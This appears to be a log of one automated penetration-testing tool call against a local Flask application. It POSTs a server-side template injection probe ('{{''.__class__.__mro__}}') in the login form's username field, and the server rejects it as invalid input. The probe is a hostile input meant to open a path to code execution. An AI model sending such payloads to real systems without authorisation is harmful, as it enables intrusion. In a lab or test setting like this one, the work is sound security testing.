# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6-2
- **Identifier**: ssti_mro_probe_post_login
- **Call ID**: 3JTpS7pz8dq4B5v1JwhQQxdU1d3

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username={{''.__class__.__mro__}}&password=x&role=employee
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (314 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 70

username=%7B%7B%27%27.__class__.__mro__%7D%7D&password=x&role=employee
[info] remote 127.0.0.1:5003 is open
[info] dns: 88ns, connect: 174.788µs, server: 3.958736ms, total: 14.908026ms
[info] response: HTTP/1.1 200 OK (body size: 71)
[info] response packet [size:236] saved to /home/djx/yakit-projects/temp/http-response-3841167685.txt
[info] response packet (236 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:28:29 GMT
Content-Type: application/json
Connection: close
Content-Length: 71

{
  "message": "Invalid input",
  "redirect": "",
  "success": false
}

``````````

## STDERR

(empty)
